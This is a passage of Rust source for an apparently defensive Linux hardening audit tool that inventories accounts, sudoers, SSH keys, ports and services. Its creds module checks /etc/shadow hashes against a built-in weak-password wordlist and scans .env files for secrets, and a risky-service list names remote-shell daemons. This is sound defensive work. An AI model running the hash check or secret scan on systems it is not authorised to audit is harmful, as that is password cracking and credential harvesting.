                        format!("{} (hash does not start with $)", user),
                    ));
                }
            }
        }
    }

    // --- sudoers: NOPASSWD and overly broad grants ---
    check_sudoers(out);

    // --- authorized_keys across home dirs ---
    for e in pw.iter().filter(|e| e.uid == 0 || e.uid >= 1000) {
        let ak = format!("{}/.ssh/authorized_keys", e.home.trim_end_matches('/'));
        if let Some(content) = util::read_file(&ak) {
            let keys: Vec<&str> = content
                .lines()
                .filter(|l| {
                    let l = l.trim();
                    !l.is_empty() && !l.starts_with('#')
                })
                .collect();
            if !keys.is_empty() {
                out.push(
                    Finding::new(
                        Severity::High,
                        "users",
                        "SSH authorized_keys present",
                        format!("{}: {} key(s) in {}", e.name, keys.len(), ak),
                    )
                    .with_fix("Confirm each key is yours; red team plants keys for persistence"
                        .to_string()),
                );
            }
        }
    }
}

fn check_sudoers(out: &mut Vec<Finding>) {
    let mut files = vec!["/etc/sudoers".to_string()];
    for name in util::list_dir("/etc/sudoers.d") {
        files.push(format!("/etc/sudoers.d/{}", name));
    }
    let mut readable_any = false;
    for path in files {
        let Some(text) = util::read_file(&path) else {
            continue;
        };
        readable_any = true;
        for raw in text.lines() {
            let line = raw.trim();
            if line.is_empty() || line.starts_with('#') || line.starts_with("Defaults") {
                continue;
            }
            if line.contains("NOPASSWD") {
                out.push(
                    Finding::new(
                        Severity::High,
                        "users",
                        "Passwordless sudo (NOPASSWD)",
                        format!("{}: {}", path, line),
                    )
                    .with_fix("Require a password unless an inject needs otherwise".to_string()),
                );
            }
            // crude catch for "<who> ALL=(ALL...) ALL"
            if line.contains("ALL=(ALL") && line.contains(") ALL") && !line.starts_with("root ")
            {
                out.push(Finding::new(
                    Severity::Medium,
                    "users",
                    "Broad sudo grant",
                    format!("{}: {}", path, line),
                ));
            }
        }
    }
    if !readable_any {
        out.push(Finding::new(
            Severity::Skipped,
            "users",
            "Sudoers unreadable",
            "need root to read /etc/sudoers".to_string(),
        ));
    }
}
```

## `src/checks/accounts.rs`

```rust
//! Local account and group inventory: one finding per account and per group,
//! so `diff` and `monitor` show exactly which one changed. Also flags group
//! membership that is equivalent to root.
//!
//! Only local files are read (`/etc/passwd`, `group`, `shadow`, `gshadow`);
//! LDAP/SSSD users are out of scope. `users.rs` covers UID-0 clones, empty
//! passwords, sudoers and SSH keys, so those are not repeated here.
//!
//! Caller: `checks::run_all` and `watch::snapshot::collect`.

use super::Ctx;
use super::users::{PwEnt, is_login_shell, parse_passwd};
use crate::model::{Finding, Severity};
use crate::util;
use std::collections::HashMap;

/// Members of these groups can become root (directly or in one step).
const ROOT_EQUIVALENT: &[&str] = &[
    "root", "sudo", "wheel", "admin", "docker", "lxd", "incus-admin", "libvirt", "disk", "shadow",
];

struct Group {
    name: String,
    gid: u32,
    members: Vec<String>,
}

fn parse_group(text: &str) -> Vec<Group> {
    text.lines()
        .filter_map(|line| {
            let f: Vec<&str> = line.split(':').collect();
            if f.len() < 4 {
                return None;
            }
            Some(Group {
                name: f[0].to_string(),
                gid: f[2].parse().ok()?,
                members: f[3]
                    .split(',')
                    .map(str::trim)
                    .filter(|m| !m.is_empty())
                    .map(str::to_string)
                    .collect(),
            })
        })
        .collect()
}

/// A person's account, as opposed to one created for a daemon.
fn is_human(e: &PwEnt) -> bool {
    e.uid == 0 || (e.uid >= 1000 && e.uid != 65534)
}

/// Describe the password fields of a shadow row without revealing the hash.
/// Including the change date makes a password reset visible to `diff`.
fn password_state(hash: &str, last_change_days: &str) -> String {
    match hash {
        "" => "EMPTY".to_string(),
        h if h.starts_with('!') || h.starts_with('*') => "locked".to_string(),
        _ => match last_change_days.parse::<u64>() {
            Ok(d) if d > 0 => {
                let when = util::fmt_unix(d.saturating_mul(86_400));
                format!("set {}", when.split(' ').next().unwrap_or(""))
            }
            _ => "set".to_string(),
        },
    }
}

fn parse_shadow(text: &str) -> HashMap<String, String> {
    text.lines()
        .filter_map(|line| {
            let f: Vec<&str> = line.split(':').collect();
            if f.len() < 3 {
                return None;
            }
            Some((f[0].to_string(), password_state(f[1], f[2])))
        })
        .collect()
}

pub fn run(ctx: &Ctx, out: &mut Vec<Finding>) {
    let users = parse_passwd();
    let groups = parse_group(&util::read_file("/etc/group").unwrap_or_default());
    let shadow = util::read_file("/etc/shadow").map(|t| parse_shadow(&t));

    if users.is_empty() {
        out.push(skipped("Local accounts unreadable", "/etc/passwd missing or empty"));
    }
    if groups.is_empty() {
        out.push(skipped("Local groups unreadable", "/etc/group missing or empty"));
    }

    list_accounts(&users, &groups, shadow.as_ref(), out);
    list_groups(&groups, out);
    flag_groups(&users, &groups, out);

    match util::read_file("/etc/gshadow") {
        Some(text) => flag_group_passwords(&text, out),
        // Alpine ships no gshadow, so only an unreadable one is worth noting.
        None if !ctx.is_root && util::exists("/etc/gshadow") => {
            out.push(skipped("Group passwords unreadable", "need root to read /etc/gshadow"))
        }
        None => {}
    }
}

fn skipped(title: &str, detail: &str) -> Finding {
    Finding::new(Severity::Skipped, "accounts", title, detail)
}

fn list_accounts(
    users: &[PwEnt],
    groups: &[Group],
    shadow: Option<&HashMap<String, String>>,
    out: &mut Vec<Finding>,
) {
    for e in users {
        let password = match shadow {
            None => "unknown (need root)",
            Some(s) => s.get(&e.name).map(String::as_str).unwrap_or("no shadow entry"),
        };
        if is_human(e) {
            let primary = groups
                .iter()
                .find(|g| g.gid == e.gid)
                .map(|g| g.name.clone())
                .unwrap_or_else(|| e.gid.to_string());
            let mut member_of = vec![primary];
            for g in groups.iter().filter(|g| g.members.contains(&e.name)) {
                if !member_of.contains(&g.name) {
                    member_of.push(g.name.clone());
                }
            }
            out.push(Finding::new(
                Severity::Info,
                "accounts",
                "Local user account",
                format!(
                    "{} uid={} groups={} shell={} home={} password={}",
                    e.name,
                    e.uid,
                    member_of.join(","),
                    e.shell,
                    e.home,
                    password
                ),
            ));
            continue;
        }
        out.push(Finding::new(
            Severity::Info,
            "accounts",
            "System account",
            format!("{}({})", e.name, e.uid),
        ));
        // Service accounts have no reason to accept a password login.
        if is_login_shell(&e.shell) && password.starts_with("set") {
            out.push(
                Finding::new(
                    Severity::Medium,
                    "accounts",
                    "System account can log in with a password",
                    format!("{} uid={} shell={}", e.name, e.uid, e.shell),
                )
                .with_fix(format!("If unexpected, lock it: passwd -l {}", e.name)),
            );
        }
    }
}

fn list_groups(groups: &[Group], out: &mut Vec<Finding>) {
    for g in groups {
        let (title, detail) = if g.members.is_empty() {
            ("Local group without members", format!("{}({})", g.name, g.gid))
        } else {
            ("Local group", format!("{}({}): {}", g.name, g.gid, g.members.join(",")))
        };
        out.push(Finding::new(Severity::Info, "accounts", title, detail));
    }
}

fn flag_groups(users: &[PwEnt], groups: &[Group], out: &mut Vec<Finding>) {
    for (i, g) in groups.iter().enumerate() {
        if let Some(other) = groups[..i].iter().find(|o| o.gid == g.gid) {
            out.push(Finding::new(
                Severity::Medium,
                "accounts",
                "Duplicate GID",
                format!("{} and {} share gid={}", g.name, other.name, g.gid),
            ));
        }

        if g.gid != 0 && !ROOT_EQUIVALENT.contains(&g.name.as_str()) {
            continue;
        }
        // Membership can come from /etc/group or from the primary GID. Stock
        // distros give a few system accounts primary GID 0 (sync, operator),
        // so that route only counts for human accounts.
        let mut members = g.members.clone();
        for e in users.iter().filter(|e| e.gid == g.gid && is_human(e)) {
            if !members.contains(&e.name) {
                members.push(e.name.clone());
            }
        }
        for m in members.iter().filter(|m| *m != "root") {
            // A daemon that can use sudo or docker is never normal; a person
            // often is. Group root itself grants file access rather than a
            // shell, and some packages (brltty) join it, so it stays MEDIUM.
            let daemon = users.iter().any(|e| e.name == *m && !is_human(e));
            let sev = if daemon && g.gid != 0 { Severity::High } else { Severity::Medium };
            out.push(
                Finding::new(
                    sev,
                    "accounts",
                    "Member of root-equivalent group",
                    format!("{} in {}", m, g.name),
                )
                .with_fix(format!("If unexpected, remove: gpasswd -d {} {}", m, g.name)),
            );
        }
    }
}

fn flag_group_passwords(gshadow: &str, out: &mut Vec<Finding>) {
    for line in gshadow.lines() {
        let mut f = line.split(':');
        let (Some(name), Some(hash)) = (f.next(), f.next()) else { continue };
        if hash.is_empty() || hash.starts_with('!') || hash.starts_with('*') {
            continue;
        }
        out.push(
            Finding::new(
                Severity::Medium,
                "accounts",
                "Group has a password",
                format!("{} (anyone who knows it can join with newgrp)", name),
            )
            .with_fix(format!("Remove it: gpasswd -r {}", name)),
        );
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn user(name: &str, uid: u32, gid: u32) -> PwEnt {
        PwEnt {
            name: name.to_string(),
            uid,
            gid,
            home: "/".to_string(),
            shell: "/bin/bash".to_string(),
        }
    }

    #[test]
    fn parses_groups_and_ignores_malformed_rows() {
        let g = parse_group("sudo:x:27:alice,bob\nbad:x:notnum:\nshort:x\nempty:x:50:\n");
        assert_eq!(g.len(), 2);
        assert_eq!(g[0].members, ["alice", "bob"]);
        assert!(g[1].members.is_empty());
    }

    #[test]
    fn password_state_never_leaks_the_hash() {
        assert_eq!(password_state("", "1"), "EMPTY");
        assert_eq!(password_state("!$6$abc", "1"), "locked");
        assert_eq!(password_state("*", ""), "locked");
        assert_eq!(password_state("$6$abc", "19723"), "set 2024-01-01");
        assert_eq!(password_state("$6$abc", ""), "set");
    }

    #[test]
    fn rates_daemon_in_privileged_group_above_person() {
        let users = [user("root", 0, 0), user("www-data", 33, 33), user("alice", 1000, 1000)];
        let groups = parse_group("root:x:0:root\nsudo:x:27:alice,www-data\ngames:x:60:alice\n");
        let mut out = Vec::new();
        flag_groups(&users, &groups, &mut out);
        let got: Vec<_> = out.iter().map(|f| (f.severity, f.detail.as_str())).collect();
        assert_eq!(
            got,
            [(Severity::Medium, "alice in sudo"), (Severity::High, "www-data in sudo")]
        );
    }

    #[test]
    fn primary_gid_zero_counts_for_people_only() {
        let users = [user("root", 0, 0), user("sync", 5, 0), user("eve", 1001, 0)];
        let mut out = Vec::new();
        flag_groups(&users, &parse_group("root:x:0:\n"), &mut out);
        assert_eq!(out.len(), 1);
        assert_eq!(out[0].detail, "eve in root");
    }

    #[test]
    fn packaged_daemon_in_group_root_is_not_high() {
        let mut out = Vec::new();
        flag_groups(&[user("brltty", 957, 957)], &parse_group("root:x:0:brltty\n"), &mut out);
        assert_eq!(out[0].severity, Severity::Medium);
    }

    #[test]
    fn flags_only_usable_group_passwords() {
        let mut out = Vec::new();
        flag_group_passwords("a:!::\nb:*::\nc:::\nd:$6$x::\n", &mut out);
        assert_eq!(out.len(), 1);
        assert!(out[0].detail.starts_with("d "));
    }
}
```

## `src/checks/creds.rs`

```rust
//! Default / weak credential checks, all local (no login attempts):
//!  1. /etc/shadow hashes tested against a small wordlist.
//!  2. Database configs that allow passwordless / trust auth.
//!  3. Plaintext secrets in common app config files.
//!
//! Caller: `checks::run_all`.

use super::Ctx;
use crate::model::{Finding, Severity};
use crate::util;

/// True if a plaintext password is empty or in the weak wordlist.
/// Shared with `checks::apps` for app-config default-credential checks.
pub(crate) fn looks_weak(pw: &str) -> bool {
    pw.is_empty() || WORDLIST.iter().any(|w| w.eq_ignore_ascii_case(pw))
}

/// Small wordlist of competition-typical weak passwords. The username itself
/// is also tested per-account (added at runtime).
pub(crate) const WORDLIST: &[&str] = &[
    "password", "Password1", "Password123", "password123", "changeme", "admin",
    "administrator", "root", "toor", "letmein", "welcome", "Welcome1", "qwerty",
    "123456", "12345678", "P@ssw0rd", "passw0rd", "cyberpatriot", "ccdc",
    "default", "guest", "test", "user", "abc123", "iloveyou", "monkey",
    "dragon", "football", "secret", "summer", "winter", "spring", "autumn",
];

/// Verify a crypt() hash against a candidate password, dispatching by prefix.
/// Returns true on match. Unsupported schemes return false (reported as skip).
fn hash_matches(hash: &str, candidate: &str) -> bool {
    if hash.starts_with("$y$") || hash.starts_with("$7$") {
        // yescrypt
        use yescrypt::{PasswordVerifier, Yescrypt};
        Yescrypt::default()
            .verify_password(candidate.as_bytes(), hash)
            .is_ok()
    } else if hash.starts_with("$2a$") || hash.starts_with("$2b$") || hash.starts_with("$2y$") {
        pwhash::bcrypt::verify(candidate, hash)
    } else if hash.starts_with("$6$")
        || hash.starts_with("$5$")
        || hash.starts_with("$1$")
    {
        // sha512, sha256, md5-crypt, DES — pwhash recognizes the format.
        pwhash::unix::verify(candidate, hash)
    } else {
        // $gy$ (gost-yescrypt) and others: not supported here.
        false
    }
}

fn weak_passwords(ctx: &Ctx, out: &mut Vec<Finding>) {
    let Some(shadow) = util::read_file("/etc/shadow") else {
        out.push(Finding::new(
            Severity::Skipped,
            "creds",
            "Weak-password check skipped",
            if ctx.is_root {
                "/etc/shadow not found".to_string()
            } else {
                "need root to read /etc/shadow".to_string()
            },
        ));
        return;
    };

    let mut unsupported = 0usize;
    for line in shadow.lines() {
        let f: Vec<&str> = line.split(':').collect();
        if f.len() < 2 {
            continue;
        }
        let (user, hash) = (f[0], f[1]);
        // Skip locked / disabled / empty (empty handled by users.rs).
        if hash.is_empty() || hash == "!" || hash == "*" || hash.starts_with('!') {
            continue;
        }
        if !hash.starts_with('$') {
            continue;
        }
        // Scheme we cannot verify?
        let supported = ["$y$", "$7$", "$6$", "$5$", "$1$", "$2a$", "$2b$", "$2y$"]
            .iter()
            .any(|p| hash.starts_with(p));
        if !supported {
            unsupported += 1;
            continue;
        }

        let mut found: Option<String> = None;
        // Candidate list: wordlist + the username itself + username+"123".
        let user_pw = user.to_string();
        let user_pw2 = format!("{}123", user);
        let candidates = WORDLIST
            .iter()
            .map(|s| s.to_string())
            .chain([user_pw, user_pw2]);
        for cand in candidates {
            if hash_matches(hash, &cand) {
                found = Some(cand);
                break;
            }
        }
        if let Some(pw) = found {
            out.push(
                Finding::new(
                    Severity::Critical,
                    "creds",
                    "Weak/default password",
                    format!("{} : \"{}\"", user, pw),
                )
                .with_fix(format!("Change immediately: passwd {}", user)),
            );
        }
    }
    if unsupported > 0 {
        out.push(Finding::new(
            Severity::Info,
            "creds",
            "Some password hashes not tested",
            format!("{} account(s) use an unsupported hash scheme", unsupported),
        ));
    }
}

fn database_auth(out: &mut Vec<Finding>) {
    // PostgreSQL pg_hba.conf with 'trust'.
    for base in ["/etc/postgresql", "/var/lib/pgsql", "/var/lib/postgresql"] {
        find_and_check(base, "pg_hba.conf", out, |path, text, out| {
            for line in text.lines() {
                let l = line.trim();
                if l.is_empty() || l.starts_with('#') {
                    continue;
                }
                if l.split_whitespace().last() == Some("trust") {
                    out.push(
                        Finding::new(
                            Severity::High,
                            "creds",
                            "PostgreSQL trust auth",
                            format!("{}: {}", path, l),
                        )
                        .with_fix("Replace 'trust' with scram-sha-256 or md5".to_string()),
                    );
                }
            }
        });
    }

    // MySQL/MariaDB: a config that sets an empty root password or skip-grant.
    for path in [
        "/etc/mysql/my.cnf",
        "/etc/my.cnf",
        "/etc/mysql/mariadb.conf.d/50-server.cnf",
    ] {
        if let Some(text) = util::read_file(path) {
            if text.lines().any(|l| l.trim().replace(' ', "").starts_with("skip-grant-tables")) {
                out.push(
                    Finding::new(
                        Severity::Critical,
                        "creds",
                        "MySQL skip-grant-tables set",
                        path.to_string(),
                    )
                    .with_fix("Remove skip-grant-tables; it disables all authentication"
                        .to_string()),
                );
            }
        }
    }
}

/// Recursively (shallow) find a filename under base and run a checker on it.
fn find_and_check(
    base: &str,
    filename: &str,
    out: &mut Vec<Finding>,
    checker: impl Fn(&str, &str, &mut Vec<Finding>) + Copy,
) {
    fn walk(
        dir: &str,
        filename: &str,
        depth: u32,
        out: &mut Vec<Finding>,
        checker: impl Fn(&str, &str, &mut Vec<Finding>) + Copy,
    ) {
        if depth > 4 {
            return;
        }
        let Ok(rd) = std::fs::read_dir(dir) else {
            return;
        };
        for e in rd.flatten() {
            let p = e.path();
            let Ok(md) = p.symlink_metadata() else { continue };
            if md.is_dir() {
                walk(&p.to_string_lossy(), filename, depth + 1, out, checker);
            } else if p.file_name().map(|n| n == filename).unwrap_or(false) {
                if let Some(text) = util::read_file(&p) {
                    checker(&p.to_string_lossy(), &text, out);
                }
            }
        }
    }
    if util::exists(base) {
        walk(base, filename, 0, out, checker);
    }
}

/// Look for plaintext secrets in generic `.env` files. App-specific config
/// files (WordPress, Gitea, Grafana, …) are handled in `checks::apps`.
fn plaintext_secrets(out: &mut Vec<Finding>) {
    for root in ["/var/www", "/srv", "/opt", "/home"] {
        scan_env(root, 0, out);
    }
}

fn scan_env(dir: &str, depth: u32, out: &mut Vec<Finding>) {
    if depth > 3 {
        return;
    }
    let Ok(rd) = std::fs::read_dir(dir) else {
        return;
    };
    for e in rd.flatten() {
        let p = e.path();
        let Ok(md) = p.symlink_metadata() else { continue };
        if md.is_dir() {
            scan_env(&p.to_string_lossy(), depth + 1, out);
        } else if p.file_name().map(|n| n == ".env").unwrap_or(false) {
            if let Some(text) = util::read_file(&p) {
                let has_secret = text.lines().any(|l| {
                    let low = l.to_lowercase();
                    (low.contains("pass") || low.contains("secret") || low.contains("key") || low.contains("token"))
                        && l.contains('=')
                        && l.split_once('=').map(|(_, v)| !v.trim().is_empty()).unwrap_or(false)
                });
                if has_secret {
                    out.push(
                        Finding::new(
                            Severity::Medium,
                            "creds",
                            "Secrets in .env file",
                            p.to_string_lossy().into_owned(),
                        )
                        .with_fix("Restrict perms (chmod 600) and rotate if exposed".to_string()),
                    );
                }
            }
        }
    }
}

pub fn run(ctx: &Ctx, out: &mut Vec<Finding>) {
    weak_passwords(ctx, out);
    database_auth(out);
    plaintext_secrets(out);
}
```

## `src/checks/ports.rs`

```rust
//! Listening ports, read directly from /proc/net/{tcp,tcp6,udp,udp6} and
//! mapped to owning processes via socket inodes in /proc/<pid>/fd.
//! No dependency on ss/netstat (which may be missing or tampered).
//!
//! Caller: `checks::run_all`.

use super::Ctx;
use crate::model::{Finding, Severity};
use crate::util;
use std::collections::HashMap;

struct Listener {
    proto: &'static str,
    local_addr: String,
    port: u16,
    inode: u64,
}

/// Parse a /proc/net/{tcp,udp} table. `want_listen` keeps only sockets in the
/// LISTEN state for TCP; for UDP every bound socket is reported.
fn parse_net(path: &str, proto: &'static str, v6: bool, tcp: bool) -> Vec<Listener> {
    let mut out = Vec::new();
    let Some(text) = util::read_file(path) else {
        return out;
    };
    for line in text.lines().skip(1) {
        let f: Vec<&str> = line.split_whitespace().collect();
        if f.len() < 10 {
            continue;
        }
        // f[1] = local_address "HEXIP:HEXPORT", f[3] = st, f[9] = inode
        let Some((hip, hport)) = f[1].split_once(':') else {
            continue;
        };
        let Ok(port) = u16::from_str_radix(hport, 16) else {
            continue;
        };
        let st = f[3];
        // TCP LISTEN == 0A. UDP: state 07 (unconnected) counts as bound.
        if tcp && st != "0A" {
            continue;
        }
        let inode: u64 = f[9].parse().unwrap_or(0);
        let addr = if v6 {
            parse_hex_ipv6(hip)
        } else {
            parse_hex_ipv4(hip)
        };
        out.push(Listener { proto, local_addr: addr, port, inode });
    }
    out
}

fn parse_hex_ipv4(h: &str) -> String {
    if h.len() != 8 {
        return h.to_string();
    }
    let b = |i: usize| u8::from_str_radix(&h[i..i + 2], 16).unwrap_or(0);
    // Little-endian in /proc.
    format!("{}.{}.{}.{}", b(6), b(4), b(2), b(0))
}

fn parse_hex_ipv6(h: &str) -> String {
    if h.len() != 32 {
        return h.to_string();
    }
    // Collapse the common all-zero (::) and v4-mapped cases for readability.
    if h.chars().all(|c| c == '0') {
        return "::".to_string();
    }
    "[ipv6]".to_string()
}

/// Build inode -> (pid, comm) map by scanning /proc/<pid>/fd for socket links.
fn socket_owners() -> HashMap<u64, (u32, String)> {
    let mut map = HashMap::new();
    for name in util::list_dir("/proc") {
        let Ok(pid) = name.parse::<u32>() else {
            continue;
        };
        let comm = util::read_file(format!("/proc/{}/comm", pid))
            .map(|s| s.trim().to_string())
            .unwrap_or_default();
        let fd_dir = format!("/proc/{}/fd", pid);
        for fd in util::list_dir(&fd_dir) {
            let link = format!("{}/{}", fd_dir, fd);
            if let Ok(target) = std::fs::read_link(&link) {
                let t = target.to_string_lossy();
                if let Some(rest) = t.strip_prefix("socket:[") {
                    if let Some(num) = rest.strip_suffix(']') {
                        if let Ok(ino) = num.parse::<u64>() {
                            map.entry(ino).or_insert((pid, comm.clone()));
                        }
                    }
                }
            }
        }
    }
    map
}

/// Ports that are routine on servers; everything else is flagged a bit louder.
fn well_known(port: u16) -> bool {
    matches!(
        port,
        22 | 80 | 443 | 53 | 25 | 110 | 143 | 465 | 587 | 993 | 995 | 3306 | 5432 | 3389
    )
}

pub fn run(_ctx: &Ctx, out: &mut Vec<Finding>) {
    let mut listeners = Vec::new();
    listeners.extend(parse_net("/proc/net/tcp", "tcp", false, true));
    listeners.extend(parse_net("/proc/net/tcp6", "tcp6", true, true));
    listeners.extend(parse_net("/proc/net/udp", "udp", false, false));
    listeners.extend(parse_net("/proc/net/udp6", "udp6", true, false));

    if listeners.is_empty() {
        out.push(Finding::new(
            Severity::Skipped,
            "ports",
            "No listening sockets parsed",
            "/proc/net/tcp unreadable or empty".to_string(),
        ));
        return;
    }

    let owners = socket_owners();

    // De-duplicate by (proto-family-agnostic proto, port, process).
    let mut seen = std::collections::HashSet::new();
    for l in &listeners {
        let (pid_s, comm) = match owners.get(&l.inode) {
            Some((pid, c)) if !c.is_empty() => (pid.to_string(), c.clone()),
            Some((pid, _)) => (pid.to_string(), "?".to_string()),
            None => ("?".to_string(), "?".to_string()),
        };
        let proto_base = l.proto.trim_end_matches('6');
        let dedup_key = format!("{}:{}:{}", proto_base, l.port, comm);
        if !seen.insert(dedup_key) {
            continue;
        }

        let sev = if comm == "?" && pid_s == "?" {
            // Can't attribute: either not root, or a hidden process.
            Severity::Medium
        } else if well_known(l.port) {
            Severity::Info
        } else {
            Severity::Low
        };

        let detail = format!(
            "{}/{} {} pid={} proc={}",
            proto_base, l.port, l.local_addr, pid_s, comm
        );
        let mut fnd = Finding::new(sev, "ports", "Listening port", detail);
        if comm == "?" {
            fnd = fnd.with_fix(
                "Could not map socket to a process; re-run as root, and investigate if still unknown"
                    .to_string(),
            );
        }
        out.push(fnd);
    }
}
```

## `src/checks/services.rs`

```rust
//! Running and enabled services (systemd or OpenRC) and container runtimes.
//!
//! Caller: `checks::run_all`.

use super::Ctx;
use crate::model::{Finding, Severity};
use crate::osdetect::Family;
use crate::util;
use std::collections::BTreeSet;
use std::time::Duration;

const T: Duration = Duration::from_secs(5);

pub fn run(ctx: &Ctx, out: &mut Vec<Finding>) {
    match ctx.family {
        Family::Alpine => {
            openrc(out);
            enabled_openrc(out);
        }
        _ => {
            if util::have("systemctl") {
                systemd(out);
                enabled_systemd(out);
            } else if util::exists("/sbin/openrc") || util::have("rc-status") {
                openrc(out);
                enabled_openrc(out);
            } else {
                out.push(Finding::new(
                    Severity::Skipped,
                    "services",
                    "No known init manager found",
                    "neither systemctl nor openrc present".to_string(),
                ));
            }
        }
    }
    containers(out);
}

fn systemd(out: &mut Vec<Finding>) {
    let Some(o) = util::run(
        "systemctl",
        &["list-units", "--type=service", "--state=running", "--no-legend", "--no-pager", "--plain"],
        T,
    ) else {
        out.push(Finding::new(
            Severity::Skipped,
            "services",
            "systemctl did not run",
            String::new(),
        ));
        return;
    };
    let mut names = Vec::new();
    for line in o.stdout.lines() {
        if let Some(unit) = line.split_whitespace().next() {
            let n = unit.trim_end_matches(".service");
            if !n.is_empty() {
                names.push(n.to_string());
            }
        }
    }
    if names.is_empty() {
        out.push(Finding::new(
            Severity::Info,
            "services",
            "Running services (systemd)",
            "none reported running".to_string(),
        ));
    } else {
        out.push(Finding::new(
            Severity::Info,
            "services",
            "Running services (systemd)",
            format!("{}: {}", names.len(), names.join(", ")),
        ));
        flag_risky(&names, out);
    }
}

fn openrc(out: &mut Vec<Finding>) {
    // `rc-status -s` lists services and state; fall back to default runlevel dir.
    if util::have("rc-status") {
        if let Some(o) = util::run("rc-status", &["--servicelist"], T) {
            let names: Vec<String> = o
                .stdout
                .lines()
                .map(|l| l.trim().split_whitespace().next().unwrap_or("").to_string())
                .filter(|s| !s.is_empty())
                .collect();
            if !names.is_empty() {
                out.push(Finding::new(
                    Severity::Info,
                    "services",
                    "Services (OpenRC)",
                    format!("{}: {}", names.len(), names.join(", ")),
                ));
                flag_risky(&names, out);
                return;
            }
        }
    }
    let started = util::list_dir("/run/openrc/started");
    if !started.is_empty() {
        out.push(Finding::new(
            Severity::Info,
            "services",
            "Started services (OpenRC)",
            format!("{}: {}", started.len(), started.join(", ")),
        ));
        flag_risky(&started, out);
    } else {
        out.push(Finding::new(
            Severity::Skipped,
            "services",
            "OpenRC state not readable",
            "rc-status unavailable and /run/openrc empty".to_string(),
        ));
    }
}

/// Unit types that can start code at boot. A socket counts: telnet, for one, is
/// usually enabled as `telnet.socket` with no service running.
const UNIT_TYPES: &str = "service,socket,path";

/// Names of active units of the given type(s), or None if systemd can't say
/// (for example in a container without a running systemd).
pub(super) fn list_active_units(types: &str) -> Option<Vec<String>> {
    let type_arg = format!("--type={}", types);
    let o = util::run(
        "systemctl",
        &["list-units", &type_arg, "--state=active", "--no-legend", "--no-pager", "--plain"],
        T,
    )?;
    let units = o.stdout.lines().filter_map(|l| l.split_whitespace().next());
    o.ok.then(|| units.map(str::to_string).collect())
}

/// Split `systemctl list-unit-files` output into (enabled, disabled) names.
fn parse_unit_files(text: &str) -> (BTreeSet<String>, BTreeSet<String>) {
    let (mut enabled, mut disabled) = (BTreeSet::new(), BTreeSet::new());
    for line in text.lines() {
        let mut it = line.split_whitespace();
        match (it.next(), it.next()) {
            (Some(n), Some("enabled" | "enabled-runtime")) => enabled.insert(n.to_string()),
            (Some(n), Some("disabled")) => disabled.insert(n.to_string()),
            _ => false,
        };
    }
    (enabled, disabled)
}

fn enabled_systemd(out: &mut Vec<Finding>) {
    let type_arg = format!("--type={}", UNIT_TYPES);
    let listing = util::run(
        "systemctl",
        &[
            "list-unit-files",
            &type_arg,
            "--state=enabled,enabled-runtime,disabled",
            "--no-legend",
            "--no-pager",
            "--plain",
        ],
        T,
    );
    let Some(listing) = listing.filter(|o| o.ok) else {
        out.push(Finding::new(
            Severity::Skipped,
            "services",
            "Enabled services unknown",
            "systemctl list-unit-files failed",
        ));
        return;
    };
    let (enabled, disabled) = parse_unit_files(&listing.stdout);
    let active = list_active_units(UNIT_TYPES).map(|v| v.into_iter().collect());
    if active.is_none() {
        out.push(Finding::new(
            Severity::Skipped,
            "services",
            "Active services unknown",
            "systemctl list-units failed; is systemd running?",
        ));
    }
    report_enabled(&enabled, Some(&disabled), active.as_ref(), out);
}

fn enabled_openrc(out: &mut Vec<Finding>) {
    let mut enabled = BTreeSet::new();
    for level in util::list_dir("/etc/runlevels") {
        // "shutdown" holds services started on the way down, not at boot.
        if level != "shutdown" {
            enabled.extend(util::list_dir(format!("/etc/runlevels/{}", level)));
        }
    }
    let started: BTreeSet<String> = util::list_dir("/run/openrc/started").into_iter().collect();
    // Nothing started means OpenRC is not running here, not that all is down.
    let active = (!started.is_empty()).then_some(&started);
    report_enabled(&enabled, None, active, out);
}

/// One finding per enabled unit, plus mismatches between enabled and active.
/// `disabled` limits "active but not enabled" to units an admin could have
/// enabled; None means every active unit qualifies.
fn report_enabled(
    enabled: &BTreeSet<String>,
    disabled: Option<&BTreeSet<String>>,
    active: Option<&BTreeSet<String>>,
    out: &mut Vec<Finding>,
) {
    let short = |n: &String| n.trim_end_matches(".service").to_string();
    let mut push = |title: &str, n: &String| {
        out.push(Finding::new(Severity::Info, "services", title, short(n)));
    };
    for n in enabled {
        push("Enabled service", n);
    }
    let mut not_running: Vec<String> = Vec::new();
    match active {
        None => not_running.extend(enabled.iter().map(short)),
        Some(active) => {
            // Templates such as getty@.service are never active themselves.
            for n in enabled.iter().filter(|n| !active.contains(*n) && !n.contains("@.")) {
                push("Enabled service not active", n);
                not_running.push(short(n));
            }
            for n in active.difference(enabled) {
                if disabled.is_none_or(|d| d.contains(n)) {
                    push("Active service not enabled", n);
                }
            }
            // Active sockets are not in the running-services list either.
            let sockets = enabled.iter().filter(|n| active.contains(*n) && n.ends_with(".socket"));
            not_running.extend(sockets.map(short));
        }
    }
    // Running services were already checked by the caller.
    flag_risky(&not_running, out);
}

/// Services that frequently indicate exposure or are red-team favorites.
fn flag_risky(names: &[String], out: &mut Vec<Finding>) {
    const RISKY: &[(&str, &str)] = &[
        ("telnet", "Cleartext remote shell; disable in favor of SSH"),
        ("telnetd", "Cleartext remote shell; disable in favor of SSH"),
        ("rsh", "Legacy cleartext remote shell; remove"),
        ("rlogin", "Legacy cleartext remote login; remove"),
        ("vsftpd", "FTP is cleartext; confirm it is a scored service"),
        ("proftpd", "FTP is cleartext; confirm it is a scored service"),
        ("tftp", "TFTP has no auth; confirm it is needed"),
        ("xinetd", "Superserver can expose legacy services; audit its config"),
        ("inetd", "Superserver can expose legacy services; audit its config"),
        ("nfs", "NFS exports can be world-readable; audit /etc/exports"),
        ("rpcbind", "RPC portmapper; limit exposure"),
    ];
    for n in names {
        let base = n.to_lowercase();
        for (needle, fix) in RISKY {
            if base.contains(needle) {
                out.push(
                    Finding::new(
                        Severity::Medium,
                        "services",
                        "Risky service enabled",
                        n.clone(),
                    )
                    .with_fix((*fix).to_string()),
                );
            }
        }
    }
}

fn containers(out: &mut Vec<Finding>) {
    for (bin, label) in [("docker", "Docker"), ("podman", "Podman")] {
        if !util::have(bin) {
            continue;
        }
        if let Some(o) = util::run(
            bin,
            &["ps", "--format", "{{.Names}} {{.Image}} {{.Ports}}"],
            T,
        ) {
            let lines: Vec<&str> = o.stdout.lines().filter(|l| !l.trim().is_empty()).collect();
            if !lines.is_empty() {
                out.push(Finding::new(
                    Severity::Info,
                    "services",
                    format!("{} containers running", label),
                    lines.join(" | "),
                ));
            }
        }
    }
    // Kubernetes hint.
